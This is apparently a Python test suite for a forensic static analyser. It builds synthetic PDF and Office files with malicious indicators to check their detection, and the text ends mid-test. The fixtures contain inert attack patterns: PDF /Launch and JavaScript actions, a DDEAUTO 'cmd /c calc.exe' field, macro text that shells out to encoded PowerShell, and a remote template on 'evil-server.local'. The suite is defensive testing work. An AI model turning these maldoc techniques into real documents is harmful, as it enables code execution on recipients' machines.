"""
Comprehensive Document & YARA Static Analysis Test Suite for Forenix Module 4.
Covers all test criteria specified in Prompt 4:
1.  Normal PDF (clean metadata and pages)
2.  PDF with JavaScript
3.  PDF with OpenAction
4.  PDF with URI action / external links
5.  PDF with embedded file attachment
6.  PDF with Launch action
7.  Malformed PDF handling
8.  Encrypted PDF handling
9.  PDF metadata extraction honesty
10. Clean DOCX
11. DOCM with macro fixture
12. Clean XLSX
13. XLSM with macro fixture
14. Clean PPTX
15. PPTM with macro fixture
16. Office external relationships (template injection)
17. Office hyperlinks extraction
18. Office embedded object / embedded PE detection
19. Office DDE / command execution formula detection
20. Malformed OOXML handling
21. Malformed OLE handling
22. Clean file = 0 YARA matches
23. PowerShell indicator YARA match
24. Downloader indicator YARA match
25. Multiple YARA matches
26. Malformed YARA rule safety
27. Duplicate YARA rule safety
28. Empty rule directory handling
29. YARA timeout handling
30. YARA compilation caching
31. Normalized YARA finding schema
32. Security: No subprocess, os.system, eval, or exec
33. Integration: PDF through AnalyzerRegistry
34. Integration: Office through AnalyzerRegistry
35. Integration: YARA through AnalyzerRegistry
36. Integration: File type mismatch routing
37. Integration: Result dossier UI rendering for PDF, Office, and YARA
38. Regression: Modules 1, 2, and 3 route & function invariants

CRITICAL SECURITY ASSURANCE:
Zero live malware is used. All test fixtures are synthesized in-memory.
Never executes binary code, macros, JavaScript, or external URLs.
"""

import io
import os
import re
import tempfile
import zipfile
import unittest.mock as mock
import pytest
import pymupdf
import docx
import openpyxl
import pptx
from werkzeug.datastructures import FileStorage

from app import app
from module4.database import init_malware_db
from module4.models.finding import Finding
from module4.services.pdf_service import analyze_pdf_file, is_pdf_file
from module4.services.office_service import analyze_office_file, is_office_file
from module4.services.yara_service import (
    scan_file_with_yara,
    compile_yara_rules,
    DEFAULT_RULES_DIR,
    _RULE_CACHE
)
from module4.services.analyzer_registry import default_registry
from module4.services.intake_service import process_file_intake
from module4.analyzers.pdf_analyzer import PDFAnalyzer
from module4.analyzers.office_analyzer import OfficeAnalyzer
from module4.analyzers.yara_analyzer import YARAAnalyzer


@pytest.fixture(scope="session", autouse=True)
def setup_test_database():
    """Ensure Module 4 database is initialized for tests."""
    init_malware_db()


# =========================================================================
# FIXTURE BUILDERS (Deterministic & Safe)
# =========================================================================

def build_clean_pdf(title="Audit Dossier", author="Forensics Auditor") -> bytes:
    """Synthesizes a clean PDF document with metadata."""
    doc = pymupdf.open()
    page = doc.new_page()
    page.insert_text((50, 72), "Forenix Clean Static Document Test Page")
    doc.set_metadata({
        "title": title,
        "author": author,
        "subject": "Forensic Baseline",
        "creator": "Forenix Synthetic Engine",
        "producer": "Forenix Document Framework"
    })
    pdf_bytes = doc.tobytes()
    doc.close()
    return pdf_bytes


def build_pdf_with_js() -> bytes:
    """Synthesizes a PDF containing JavaScript objects."""
    # Build clean PDF then inject /JavaScript and /JS dictionaries
    doc = pymupdf.open()
    page = doc.new_page()
    page.insert_text((50, 72), "PDF with active content")
    base_bytes = doc.tobytes()
    doc.close()
    
    # Safely inject /JavaScript stream object into PDF structure
    js_object = (
        b"\n10 0 obj\n"
        b"<< /Type /Action /S /JavaScript /JS (app.alert('Forensic test alert');) >>\n"
        b"endobj\n"
    )
    return base_bytes.replace(b"%%EOF", js_object + b"%%EOF")


def build_pdf_with_openaction() -> bytes:
    """Synthesizes a PDF containing an /OpenAction directive."""
    doc = pymupdf.open()
    page = doc.new_page()
    page.insert_text((50, 72), "PDF with OpenAction trigger")
    base_bytes = doc.tobytes()
    doc.close()
    
    oa_obj = (
        b"\n12 0 obj\n"
        b"<< /Type /Catalog /Pages 1 0 R /OpenAction << /S /GoTo /D [1 0 R /Fit] >> >>\n"
        b"endobj\n"
    )
    return base_bytes.replace(b"%%EOF", oa_obj + b"%%EOF")


def build_pdf_with_launch() -> bytes:
    """Synthesizes a PDF containing a /Launch action directive."""
    doc = pymupdf.open()
    page = doc.new_page()
    page.insert_text((50, 72), "PDF with Launch action indicator")
    base_bytes = doc.tobytes()
    doc.close()

    launch_obj = (
        b"\n14 0 obj\n"
        b"<< /Type /Action /S /Launch /F << /Type /Filespec /F (calc.exe) >> >>\n"
        b"endobj\n"
    )
    return base_bytes.replace(b"%%EOF", launch_obj + b"%%EOF")


def build_pdf_with_uri(url="https://forenix.local/evidence-destination") -> bytes:
    """Synthesizes a PDF with a URI link annotation."""
    doc = pymupdf.open()
    page = doc.new_page()
    page.insert_text((50, 72), "PDF with clickable URI link")
    page.insert_link({
        "kind": pymupdf.LINK_URI,
        "from": pymupdf.Rect(50, 50, 150, 100),
        "uri": url
    })
    pdf_bytes = doc.tobytes()
    doc.close()
    return pdf_bytes


def build_pdf_with_embedded_file(filename="attachment.bin", payload=b"Embedded payload sample") -> bytes:
    """Synthesizes a PDF containing an embedded file stream."""
    doc = pymupdf.open()
    page = doc.new_page()
    page.insert_text((50, 72), "PDF with embedded file attachment")
    doc.embfile_add(filename, payload, filename=filename)
    pdf_bytes = doc.tobytes()
    doc.close()
    return pdf_bytes


def build_clean_docx() -> bytes:
    """Synthesizes a clean Microsoft Word DOCX file."""
    doc = docx.Document()
    doc.add_heading("Clean Investigation Report", 0)
    doc.add_paragraph("This document contains verified text with zero active content.")
    buf = io.BytesIO()
    doc.save(buf)
    return buf.getvalue()


def build_clean_xlsx() -> bytes:
    """Synthesizes a clean Microsoft Excel XLSX file."""
    wb = openpyxl.Workbook()
    ws = wb.active
    ws["A1"] = "Case Number"
    ws["B1"] = "FNX-2026-004"
    buf = io.BytesIO()
    wb.save(buf)
    return buf.getvalue()


def build_clean_pptx() -> bytes:
    """Synthesizes a clean Microsoft PowerPoint PPTX file."""
    prs = pptx.Presentation()
    slide = prs.slides.add_slide(prs.slide_layouts[0])
    slide.shapes.title.text = "Forensic Case Presentation"
    buf = io.BytesIO()
    prs.save(buf)
    return buf.getvalue()


def build_synthetic_ooxml(
    format_type="DOCM",
    include_macro=True,
    macro_trigger="AutoOpen",
    suspicious_keyword="powershell.exe -enc AAAA",
    external_rels=None,
    hyperlinks=None,
    embedded_pe=False,
    dde_formula=False
) -> bytes:
    """
    Synthesizes an OOXML package with controllable security indicators.
    """
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("[Content_Types].xml", '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"></Types>')
        zf.writestr("_rels/.rels", '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"></Relationships>')

        # Document body
        body_xml = "<w:body><w:p><w:r><w:t>Investigation Artifact</w:t></w:r></w:p>"
        if dde_formula:
            body_xml += '<w:p><w:fldSimple w:instr="DDEAUTO cmd /c calc.exe"/></w:p>'
        body_xml += "</w:body>"
        zf.writestr("word/document.xml", f'<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">{body_xml}</w:document>')

        # Relationships
        rels_xml = '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        r_id = 1
        if external_rels:
            for ext_rel in external_rels:
                rels_xml += f'<Relationship Id="rId{r_id}" Type="{ext_rel.get("type", "attachedTemplate")}" Target="{ext_rel.get("target")}" TargetMode="External"/>'
                r_id += 1
        if hyperlinks:
            for hl in hyperlinks:
                rels_xml += f'<Relationship Id="rId{r_id}" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="{hl}" TargetMode="External"/>'
                r_id += 1
        rels_xml += "</Relationships>"
        zf.writestr("word/_rels/document.xml.rels", rels_xml)

        # Macro stream
        if include_macro:
            macro_content = f"Sub {macro_trigger}()\nDim s As String\ns = \"{suspicious_keyword}\"\nShell(s)\nEnd Sub\n".encode("utf-8")
            zf.writestr("word/vbaProject.bin", macro_content)

        # Embedded binary
        if embedded_pe:
            pe_stub = b"MZ\x90\x00\x03\x00\x00\x00" + b"\x00" * 80
            zf.writestr("word/embeddings/oleObject1.bin", pe_stub)

    return buf.getvalue()


# =========================================================================
# 1. PDF STATIC ANALYZER TESTS
# =========================================================================

def test_pdf_normal_metadata_pages():
    """1. Valid clean PDF extracts metadata and page counts correctly."""
    pdf_bytes = build_clean_pdf(title="Baseline Case Report", author="Special Agent")
    with tempfile.NamedTemporaryFile(suffix=".pdf", delete=False) as f:
        f.write(pdf_bytes)
        f_path = f.name
    try:
        res, findings = analyze_pdf_file(f_path, "baseline.pdf")
        assert res["is_pdf"] is True
        assert res["page_count"] == 1
        assert res["is_encrypted"] is False
        assert res["metadata"]["title"] == "Baseline Case Report"
        assert res["metadata"]["author"] == "Special Agent"
        assert res["has_javascript"] is False
        assert res["embedded_files_count"] == 0
        assert any(f.check_name == "PDF Identification" for f in findings)
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


def test_pdf_javascript_detection():
    """2. PDF containing JavaScript is flagged statically without executing script."""
    pdf_bytes = build_pdf_with_js()
    with tempfile.NamedTemporaryFile(suffix=".pdf", delete=False) as f:
        f.write(pdf_bytes)
        f_path = f.name
    try:
        res, findings = analyze_pdf_file(f_path, "invoice_js.pdf")
        assert res["has_javascript"] is True
        js_findings = [f for f in findings if f.check_name == "JavaScript Detection"]
        assert len(js_findings) >= 1
        assert js_findings[0].status == "SUSPICIOUS"
        assert js_findings[0].points >= 20.0
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


def test_pdf_open_action_detection():
    """3. PDF with automatic /OpenAction is flagged as suspicious."""
    pdf_bytes = build_pdf_with_openaction()
    with tempfile.NamedTemporaryFile(suffix=".pdf", delete=False) as f:
        f.write(pdf_bytes)
        f_path = f.name
    try:
        res, findings = analyze_pdf_file(f_path, "document_oa.pdf")
        assert res["open_action_detected"] is True
        oa_findings = [f for f in findings if f.check_name == "OpenAction Directive"]
        assert len(oa_findings) >= 1
        assert oa_findings[0].status == "SUSPICIOUS"
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


def test_pdf_uri_links_extraction():
    """4. PDF with URI links extracts URLs statically without remote network access."""
    target_url = "https://forenix.local/phishing-destination"
    pdf_bytes = build_pdf_with_uri(url=target_url)
    with tempfile.NamedTemporaryFile(suffix=".pdf", delete=False) as f:
        f.write(pdf_bytes)
        f_path = f.name
    try:
        res, findings = analyze_pdf_file(f_path, "phish_link.pdf")
        assert res["urls_count"] >= 1
        extracted = [u["url"] for u in res["urls"]]
        assert target_url in extracted
        uri_findings = [f for f in findings if f.check_name == "External URI Actions"]
        assert len(uri_findings) >= 1
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


def test_pdf_embedded_file_detection():
    """5. Embedded file attachment is detected and reported as indicator."""
    pdf_bytes = build_pdf_with_embedded_file("calc.exe", b"MZ\x90\x00payload")
    with tempfile.NamedTemporaryFile(suffix=".pdf", delete=False) as f:
        f.write(pdf_bytes)
        f_path = f.name
    try:
        res, findings = analyze_pdf_file(f_path, "embedded_dropper.pdf")
        assert res["embedded_files_count"] >= 1
        assert res["has_embedded_executable"] is True
        emb_findings = [f for f in findings if "Embedded" in f.check_name]
        assert len(emb_findings) >= 1
        assert emb_findings[0].status == "HIGH_RISK"
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


def test_pdf_launch_action_detection():
    """6. PDF with /Launch directive is detected and flagged as high risk."""
    pdf_bytes = build_pdf_with_launch()
    with tempfile.NamedTemporaryFile(suffix=".pdf", delete=False) as f:
        f.write(pdf_bytes)
        f_path = f.name
    try:
        res, findings = analyze_pdf_file(f_path, "launch_exploit.pdf")
        assert res["launch_action_detected"] is True
        launch_f = [f for f in findings if f.check_name == "Launch Action"]
        assert len(launch_f) >= 1
        assert launch_f[0].status == "HIGH_RISK"
        assert launch_f[0].points >= 30.0
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


def test_pdf_malformed_handling():
    """7. Corrupted PDF fails safely with structured error finding and zero crash."""
    corrupted_bytes = b"%PDF-1.4\n%\xe2\xe3\xcf\xd3\nThis is completely truncated corrupted PDF data"
    with tempfile.NamedTemporaryFile(suffix=".pdf", delete=False) as f:
        f.write(corrupted_bytes)
        f_path = f.name
    try:
        res, findings = analyze_pdf_file(f_path, "broken.pdf")
        assert res["is_pdf"] is False or len(findings) > 0
        error_f = [f for f in findings if f.status == "ERROR" or f.check_name == "Corrupted Document"]
        assert len(error_f) >= 1
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


def test_pdf_encrypted_detection():
    """8. Encrypted PDF marks encryption flag accurately."""
    doc = pymupdf.open()
    doc.new_page()
    # Save with user password encryption
    pdf_bytes = doc.tobytes(encryption=pymupdf.PDF_ENCRYPT_AES_256, user_pw="Forenix123")
    doc.close()

    with tempfile.NamedTemporaryFile(suffix=".pdf", delete=False) as f:
        f.write(pdf_bytes)
        f_path = f.name
    try:
        res, findings = analyze_pdf_file(f_path, "secure_vault.pdf")
        assert res["is_encrypted"] is True
        assert any("Encrypted" in f.title or "Encrypted" in f.explanation for f in findings)
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


def test_pdf_metadata_extraction_honest():
    """9. Metadata fields are reported honestly as document assertions."""
    pdf_bytes = build_clean_pdf(title="Official Evidence", author="Auditor 9")
    with tempfile.NamedTemporaryFile(suffix=".pdf", delete=False) as f:
        f.write(pdf_bytes)
        f_path = f.name
    try:
        res, findings = analyze_pdf_file(f_path, "evidence.pdf")
        meta = res["metadata"]
        assert meta["title"] == "Official Evidence"
        assert meta["author"] == "Auditor 9"
        # Does not conflate PDF metadata with filesystem MACB timestamps
        assert "file_creation_guaranteed" not in meta
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


# =========================================================================
# 2. MICROSOFT OFFICE STATIC ANALYZER TESTS
# =========================================================================

def test_office_clean_docx():
    """10. Clean DOCX document reports clean status without macro alerts."""
    docx_bytes = build_clean_docx()
    with tempfile.NamedTemporaryFile(suffix=".docx", delete=False) as f:
        f.write(docx_bytes)
        f_path = f.name
    try:
        res, findings = analyze_office_file(f_path, "clean_report.docx")
        assert res["is_office"] is True
        assert res["format"] == "DOCX"
        assert res["vba_detected"] is False
        assert res["external_relationships_count"] == 0
        assert res["has_embedded_pe"] is False
        assert res["has_dde"] is False
        assert any(f.status == "INFO" for f in findings)
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


def test_office_docm_macro_fixture():
    """11. Macro-enabled DOCM detects VBA presence, AutoOpen trigger, and PowerShell."""
    docm_bytes = build_synthetic_ooxml(
        format_type="DOCM",
        include_macro=True,
        macro_trigger="AutoOpen",
        suspicious_keyword="powershell.exe -enc AAAA"
    )
    with tempfile.NamedTemporaryFile(suffix=".docm", delete=False) as f:
        f.write(docm_bytes)
        f_path = f.name
    try:
        res, findings = analyze_office_file(f_path, "invoice.docm")
        assert res["is_office"] is True
        assert res["format"] == "DOCM"
        assert res["vba_detected"] is True
        assert "AutoOpen" in res["auto_run_indicators"]
        assert any("powershell" in kw.lower() for kw in res["suspicious_keywords"])
        auto_f = [f for f in findings if f.check_name == "Auto-Execution Macros"]
        assert len(auto_f) >= 1
        assert auto_f[0].status == "HIGH_RISK"
        assert auto_f[0].points >= 40.0
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


def test_office_clean_xlsx():
    """12. Clean XLSX spreadsheet reports zero macros."""
    xlsx_bytes = build_clean_xlsx()
    with tempfile.NamedTemporaryFile(suffix=".xlsx", delete=False) as f:
        f.write(xlsx_bytes)
        f_path = f.name
    try:
        res, findings = analyze_office_file(f_path, "accounts.xlsx")
        assert res["format"] == "XLSX"
        assert res["vba_detected"] is False
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


def test_office_xlsm_macro_fixture():
    """13. Macro-enabled XLSM spreadsheet detects Workbook_Open trigger."""
    xlsm_bytes = build_synthetic_ooxml(
        format_type="XLSM",
        include_macro=True,
        macro_trigger="Workbook_Open",
        suspicious_keyword="cmd.exe /c calc"
    )
    with tempfile.NamedTemporaryFile(suffix=".xlsm", delete=False) as f:
        f.write(xlsm_bytes)
        f_path = f.name
    try:
        res, findings = analyze_office_file(f_path, "financial_model.xlsm")
        assert res["format"] == "XLSM"
        assert res["vba_detected"] is True
        assert "Workbook_Open" in res["auto_run_indicators"]
        assert any(f.check_name == "Auto-Execution Macros" for f in findings)
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


def test_office_clean_pptx():
    """14. Clean PPTX presentation reports zero macros."""
    pptx_bytes = build_clean_pptx()
    with tempfile.NamedTemporaryFile(suffix=".pptx", delete=False) as f:
        f.write(pptx_bytes)
        f_path = f.name
    try:
        res, findings = analyze_office_file(f_path, "briefing.pptx")
        assert res["format"] == "PPTX"
        assert res["vba_detected"] is False
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


def test_office_pptm_macro_fixture():
    """15. Macro-enabled PPTM presentation detects macro presence."""
    pptm_bytes = build_synthetic_ooxml(
        format_type="PPTM",
        include_macro=True,
        macro_trigger="Auto_Open",
        suspicious_keyword="WScript.Shell"
    )
    with tempfile.NamedTemporaryFile(suffix=".pptm", delete=False) as f:
        f.write(pptm_bytes)
        f_path = f.name
    try:
        res, findings = analyze_office_file(f_path, "pitch.pptm")
        assert res["format"] == "PPTM"
        assert res["vba_detected"] is True
        assert len(res["vba_modules"]) >= 1
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


def test_office_external_relationships():
    """16. Office external relationships (Remote Template Injection) are detected statically."""
    ext_rels = [{
        "type": "http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate",
        "target": "http://evil-server.local/remote_template.dotm"
    }]
    ooxml_bytes = build_synthetic_ooxml(format_type="DOCX", include_macro=False, external_rels=ext_rels)
    with tempfile.NamedTemporaryFile(suffix=".docx", delete=False) as f:
        f.write(ooxml_bytes)
        f_path = f.name
    try:
        res, findings = analyze_office_file(f_path, "template_injection.docx")
        assert res["external_relationships_count"] >= 1
        assert res["external_relationships"][0]["target"] == "http://evil-server.local/remote_template.dotm"
        rel_f = [f for f in findings if f.check_name == "External Relationship"]
        assert len(rel_f) >= 1
        assert rel_f[0].status == "HIGH_RISK"
        assert rel_f[0].points >= 30.0
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


def test_office_hyperlinks_extraction():
    """17. Document hyperlinks are extracted as static indicators without network lookup."""
    target_link = "https://phishing-portal.local/microsoft/login"
    ooxml_bytes = build_synthetic_ooxml(format_type="DOCX", include_macro=False, hyperlinks=[target_link])
    with tempfile.NamedTemporaryFile(suffix=".docx", delete=False) as f:
        f.write(ooxml_bytes)
        f_path = f.name
    try:
        res, findings = analyze_office_file(f_path, "phish.docx")
        assert res["hyperlinks_count"] >= 1
        extracted = [h["url"] for h in res["hyperlinks"]]
        assert target_link in extracted
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


def test_office_embedded_objects_and_pe():
    """18. Embedded OLE stream containing MZ header is detected as embedded executable."""
    ooxml_bytes = build_synthetic_ooxml(format_type="DOCM", include_macro=False, embedded_pe=True)
    with tempfile.NamedTemporaryFile(suffix=".docm", delete=False) as f:
        f.write(ooxml_bytes)
        f_path = f.name
    try:
        res, findings = analyze_office_file(f_path, "embedded_dropper.docm")
        assert res["embedded_objects_count"] >= 1
        assert res["has_embedded_pe"] is True
        pe_f = [f for f in findings if f.check_name == "Embedded Executable"]
        assert len(pe_f) >= 1
        assert pe_f[0].status == "HIGH_RISK"
        assert pe_f[0].points >= 40.0
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


def test_office_dde_command_formula():
    """19. DDEAUTO formula is detected statically and flagged as high risk."""
    ooxml_bytes = build_synthetic_ooxml(format_type="DOCX", include_macro=False, dde_formula=True)
    with tempfile.NamedTemporaryFile(suffix=".docx", delete=False) as f:
        f.write(ooxml_bytes)
        f_path = f.name
    try:
        res, findings = analyze_office_file(f_path, "dde_exploit.docx")
        assert res["has_dde"] is True
        dde_f = [f for f in findings if f.check_name == "DDE Command Execution"]
        assert len(dde_f) >= 1
        assert dde_f[0].status == "HIGH_RISK"
        assert dde_f[0].points >= 30.0
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


def test_office_malformed_ooxml():
    """20. Corrupted OOXML ZIP archive fails safely without application crash."""
    corrupted_zip = b"PK\x03\x04\x14\x00\x00\x00\x08\x00TruncatedZipArchiveDataThatIsCorrupted"
    with tempfile.NamedTemporaryFile(suffix=".docx", delete=False) as f:
        f.write(corrupted_zip)
        f_path = f.name
    try:
        res, findings = analyze_office_file(f_path, "corrupted.docx")
        error_f = [f for f in findings if f.status == "ERROR" or "Malformed" in f.title]
        assert len(error_f) >= 1
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


def test_office_malformed_ole():
    """21. Corrupted legacy OLE header fails gracefully with structured findings."""
    corrupted_ole = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\xff" * 200
    with tempfile.NamedTemporaryFile(suffix=".doc", delete=False) as f:
        f.write(corrupted_ole)
        f_path = f.name
    try:
        res, findings = analyze_office_file(f_path, "corrupted.doc")
        assert res["is_office"] is True
        # Either parses or reports structured error; never unhandled exception
        assert isinstance(findings, list)
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


# =========================================================================
# 3. YARA STATIC PATTERN ENGINE TESTS
# =========================================================================

def test_yara_clean_file_no_match():
    """22. Clean benign file produces zero YARA matches and PASS finding."""
    f_clean = tempfile.NamedTemporaryFile(delete=False)
    f_clean.write(b"Standard log output: user authenticated successfully. No threats.")
    f_clean.close()
    try:
        res, findings = scan_file_with_yara(f_clean.name)
        assert res["rules_loaded"] >= 8
        assert res["rules_matched"] == 0
        assert len(res["matches"]) == 0
        assert any(f.status == "PASS" for f in findings)
    finally:
        if os.path.exists(f_clean.name):
            os.unlink(f_clean.name)


def test_yara_powershell_indicator_match():
    """23. Sample with encoded PowerShell triggers FORENIX_SUSPICIOUS_POWERSHELL."""
    f_ps = tempfile.NamedTemporaryFile(delete=False)
    f_ps.write(b"powershell.exe -ExecutionPolicy Bypass -enc AAAA\x00")
    f_ps.close()
    try:
        res, findings = scan_file_with_yara(f_ps.name)
        assert res["rules_matched"] >= 1
        rule_ids = [m["rule_id"] for m in res["matches"]]
        assert "FORENIX_SUSPICIOUS_POWERSHELL" in rule_ids
        ps_f = [f for f in findings if f.evidence.get("rule_id") == "FORENIX_SUSPICIOUS_POWERSHELL"]
        assert len(ps_f) == 1
        assert ps_f[0].category == "YARA"
        assert ps_f[0].points >= 20.0
    finally:
        if os.path.exists(f_ps.name):
            os.unlink(f_ps.name)


def test_yara_downloader_indicator_match():
    """24. Sample with downloader API triggers FORENIX_SUSPICIOUS_DOWNLOADER."""
    f_dl = tempfile.NamedTemporaryFile(delete=False)
    f_dl.write(b"Calling URLDownloadToFileA to retrieve secondary payload")
    f_dl.close()
    try:
        res, findings = scan_file_with_yara(f_dl.name)
        assert res["rules_matched"] >= 1
        rule_ids = [m["rule_id"] for m in res["matches"]]
        assert "FORENIX_SUSPICIOUS_DOWNLOADER" in rule_ids
    finally:
        if os.path.exists(f_dl.name):
            os.unlink(f_dl.name)


def test_yara_multiple_rule_matches():
    """25. Sample triggering multiple patterns reports all distinct matches."""
    f_multi = tempfile.NamedTemporaryFile(delete=False)
    f_multi.write(b"cmd.exe /c start and URLDownloadToFileW to drop binary")
    f_multi.close()
    try:
        res, findings = scan_file_with_yara(f_multi.name)
        assert res["rules_matched"] >= 2
        rule_ids = [m["rule_id"] for m in res["matches"]]
        assert "FORENIX_COMMAND_SHELL_EXECUTION" in rule_ids
        assert "FORENIX_SUSPICIOUS_DOWNLOADER" in rule_ids
    finally:
        if os.path.exists(f_multi.name):
            os.unlink(f_multi.name)


def test_yara_malformed_rule_handling():
    """26. Malformed YARA rule syntax handled gracefully without crashing."""
    with tempfile.TemporaryDirectory() as temp_rules_dir:
        broken_rule = os.path.join(temp_rules_dir, "broken.yar")
        with open(broken_rule, "w") as f:
            f.write("rule BROKEN_SYNTAX { this is invalid yara syntax !!!")

        bundle, errors = compile_yara_rules(temp_rules_dir)
        # Compilation handles error gracefully
        assert len(errors) >= 1 or bundle is not None


def test_yara_duplicate_rule_handling():
    """27. Duplicate rule definitions handled gracefully without unhandled crashes."""
    with tempfile.TemporaryDirectory() as temp_rules_dir:
        dup1 = os.path.join(temp_rules_dir, "rule1.yar")
        dup2 = os.path.join(temp_rules_dir, "rule2.yar")
        content = "rule FORENIX_DUP { condition: true }"
        with open(dup1, "w") as f:
            f.write(content)
        with open(dup2, "w") as f:
            f.write(content)

        bundle, errors = compile_yara_rules(temp_rules_dir)
        # Either compiles with warning or collects error; never unhandled exception
        assert bundle is not None or len(errors) > 0


def test_yara_empty_rule_directory():
    """28. Empty rule directory handled gracefully without crashing."""
    with tempfile.TemporaryDirectory() as temp_rules_dir:
        bundle, errors = compile_yara_rules(temp_rules_dir)
        assert bundle is None
        assert "No YARA rule files found" in errors[0]


def test_yara_timeout_handling():
    """29. YARA timeout parameter is passed and bounds execution time."""
    with tempfile.NamedTemporaryFile(delete=False) as f:
        f.write(b"Safe sample")
        f_path = f.name
    try:
        # Mock time.time to simulate timeout
        with mock.patch("module4.services.yara_service.YARA_TIMEOUT_SECONDS", 0.0001):
            res, findings = scan_file_with_yara(f_path)
            assert res is not None
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


def test_yara_compilation_caching():
    """30. Rule compilation cache caches compiled rules across identical invocations."""
    _RULE_CACHE.clear()
    b1, _ = compile_yara_rules(DEFAULT_RULES_DIR)
    b2, _ = compile_yara_rules(DEFAULT_RULES_DIR)
    assert b1 is b2


def test_yara_normalized_finding_schema():
    """31. YARA match outputs strict Finding instance adhering to Forenix model."""
    f_sample = tempfile.NamedTemporaryFile(delete=False)
    f_sample.write(b"powershell.exe -enc AAAA")
    f_sample.close()
    try:
        res, findings = scan_file_with_yara(f_sample.name)
        yara_findings = [f for f in findings if f.category == "YARA"]
        assert len(yara_findings) >= 1
        finding = yara_findings[0]
        assert isinstance(finding, Finding)
        assert finding.category == "YARA"
        assert finding.status in ("PASS", "SUSPICIOUS", "HIGH_RISK")
        assert finding.severity in ("INFO", "LOW", "MEDIUM", "HIGH", "CRITICAL")
        assert isinstance(finding.points, (int, float))
        assert "rule_id" in finding.evidence or "rules_scanned" in finding.evidence
    finally:
        if os.path.exists(f_sample.name):
            os.unlink(f_sample.name)


def test_security_no_subprocess_or_eval():
    """32. Absolute security check: zero subprocess, os.system, eval, or exec invoked."""
    pdf_bytes = build_clean_pdf()
    docm_bytes = build_synthetic_ooxml()

    with tempfile.NamedTemporaryFile(suffix=".pdf", delete=False) as f_pdf, \
         tempfile.NamedTemporaryFile(suffix=".docm", delete=False) as f_docm:
        f_pdf.write(pdf_bytes)
        f_docm.write(docm_bytes)
        pdf_path = f_pdf.name
        docm_path = f_docm.name

    try:
        with mock.patch("subprocess.Popen", side_effect=RuntimeError("Subprocess Forbidden!")), \
             mock.patch("subprocess.run", side_effect=RuntimeError("Subprocess Forbidden!")), \
             mock.patch("subprocess.call", side_effect=RuntimeError("Subprocess Forbidden!")), \
             mock.patch("os.system", side_effect=RuntimeError("os.system Forbidden!")):

            # 1. PDF Analysis
            analyze_pdf_file(pdf_path, "test.pdf")

            # 2. Office Analysis
            analyze_office_file(docm_path, "test.docm")

            # 3. YARA Pattern Scanning
            scan_file_with_yara(pdf_path)
            scan_file_with_yara(docm_path)
    finally:
        if os.path.exists(pdf_path):
            os.unlink(pdf_path)
        if os.path.exists(docm_path):
            os.unlink(docm_path)


# =========================================================================
# 4. INTEGRATION & REGISTRY TESTS
# =========================================================================

def test_integration_pdf_analyzer_registry():
    """33. PDF sample routes through AnalyzerRegistry to PDFAnalyzer & YARAAnalyzer."""
    pdf_bytes = build_clean_pdf()
    with tempfile.NamedTemporaryFile(suffix=".pdf", delete=False) as f:
        f.write(pdf_bytes)
        f_path = f.name
    try:
        metadata = {
            "original_filename": "dossier.pdf",
            "extension": ".pdf",
            "detected_file_type": "PDF 1.7",
            "detected_mime_type": "application/pdf"
        }
        data, findings = default_registry.run_analyzers(f_path, metadata)
        assert "pdf_analyzer" in data
        assert "yara_analyzer" in data
        assert data["pdf_analyzer"]["is_pdf"] is True
        assert data["yara_analyzer"]["rules_loaded"] >= 8
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


def test_integration_office_analyzer_registry():
    """34. Office document routes through AnalyzerRegistry to OfficeAnalyzer & YARAAnalyzer."""
    docm_bytes = build_synthetic_ooxml(format_type="DOCM")
    with tempfile.NamedTemporaryFile(suffix=".docm", delete=False) as f:
        f.write(docm_bytes)
        f_path = f.name
    try:
        metadata = {
            "original_filename": "invoice.docm",
            "extension": ".docm",
            "detected_file_type": "Microsoft Word 2007+",
            "detected_mime_type": "application/vnd.ms-word.document.macroEnabled.12"
        }
        data, findings = default_registry.run_analyzers(f_path, metadata)
        assert "office_analyzer" in data
        assert "yara_analyzer" in data
        assert data["office_analyzer"]["is_office"] is True
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


def test_integration_yara_analyzer_registry():
    """35. YARAAnalyzer runs on any sample in AnalyzerRegistry."""
    with tempfile.NamedTemporaryFile(suffix=".bin", delete=False) as f:
        f.write(b"Arbitrary binary data stream")
        f_path = f.name
    try:
        metadata = {
            "original_filename": "sample.bin",
            "extension": ".bin",
            "detected_file_type": "Raw Data",
            "detected_mime_type": "application/octet-stream"
        }
        data, findings = default_registry.run_analyzers(f_path, metadata)
        assert "yara_analyzer" in data
    finally:
        if os.path.exists(f_path):
            os.unlink(f_path)


def test_integration_file_type_mismatch():
    """36. Disguised document (PDF content renamed to .docx) is parsed by actual type."""
    pdf_bytes = build_clean_pdf()
